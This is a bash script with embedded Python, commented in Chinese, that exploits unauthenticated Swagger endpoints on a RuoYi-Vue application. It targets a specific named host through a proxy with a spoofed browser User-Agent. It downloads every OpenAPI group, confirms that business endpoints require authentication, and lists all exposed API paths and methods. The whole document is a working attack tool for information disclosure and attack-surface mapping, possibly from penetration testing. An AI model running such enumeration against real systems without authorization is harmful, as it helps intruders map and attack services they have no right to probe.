#!/usr/bin/env bash
# RuoYi-Vue /prod-api Swagger 未授权文档提取
# 用法: HOST=attr-p6h1vd8kqe.attrhop.com PROXY=http://127.0.0.1:17890 bash swagger_dump.sh
set -u
HOST="${HOST:?需要 HOST}"
PROXY="${PROXY:-}"
PREFIX="${PREFIX:-/prod-api}"          # RuoYi 常见: /prod-api(生产) /api(开发) /dev-api
CURL="curl -sk --ssl-no-revoke --connect-timeout 15 --max-time 40"
[ -n "$PROXY" ] && CURL="$CURL -x $PROXY"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo "== 1) 资源列表：泄露文档分组名与 api-docs 地址 =="
$CURL -H "Host: $HOST" -H "User-Agent: $UA" -H "Accept: */*" \
      "https://$HOST${PREFIX}/swagger-resources" -o swagger_resources.json \
      -w 'HTTP %{http_code}  %{content_type}  %{size_download}B\n'
head -c 2000 swagger_resources.json; echo

echo "== 2) 逐分组取全量 OpenAPI =="
python3 - <<'PY'
import json, urllib.parse, subprocess, os, sys
host = os.environ["HOST"]; prefix = os.environ.get("PREFIX", "/prod-api")
proxy = os.environ.get("PROXY", "")
try:
    groups = json.load(open("swagger_resources.json", encoding="utf-8"))
except Exception as e:
    sys.exit(f"资源列表不是 JSON（可能被 SPA 兜底或鉴权拦截）: {e}")
base = ["curl", "-sk", "--ssl-no-revoke"]
if proxy: base += ["-x", proxy]
for g in groups:
    name = g.get("name"); url = g.get("url")
    if not url: continue
    full = f"https://{host}{prefix}{url if url.startswith('/') else '/'+url}"
    out = f"apidocs_{urllib.parse.quote(name, safe='')}.json"
    subprocess.run(base + ["-H", f"Host: {host}", "-H", "Accept: application/json",
                           full, "-o", out, "-w",
                           f"[{name}] HTTP %{{http_code}}  %{{content_type}}  %{{size_download}}B\n"])
PY

echo "== 3) 负控：裸打文档里的业务接口，应 401 =="
$CURL -o /dev/null -H "Host: $HOST" -H "User-Agent: $UA" \
      -w 'GET %{url_effective} -> HTTP %{http_code}\n' \
      "https://$HOST${PREFIX}/mesh/zone/platform/list"

echo "== 4) 解析：列出全部 path / method / tag =="
python3 - <<'PY'
import json, glob
tot = 0
for f in glob.glob("apidocs_*.json"):
    try:
        d = json.load(open(f, encoding="utf-8"))
    except Exception as e:
        print(f"{f}: 非 JSON ({e})"); continue
    if not isinstance(d, dict) or "paths" not in d:
        print(f"{f}: 无 paths（可能鉴权拦截/空文档）"); continue
    info = d.get("info", {})
    print(f"\n### {f}  title={info.get('title')}  version={info.get('version')}  swagger={d.get('swagger')}")
    for p, ops in d["paths"].items():
        for m, op in (ops or {}).items():
            if m.lower() not in ("get","post","put","delete","patch"): continue
            tot += 1
            tags = ",".join(op.get("tags") or [])
            print(f"  {m.upper():6} {p:55} [{tags}] {op.get('summary','')}")
print(f"\nTOTAL ops = {tot}")
PY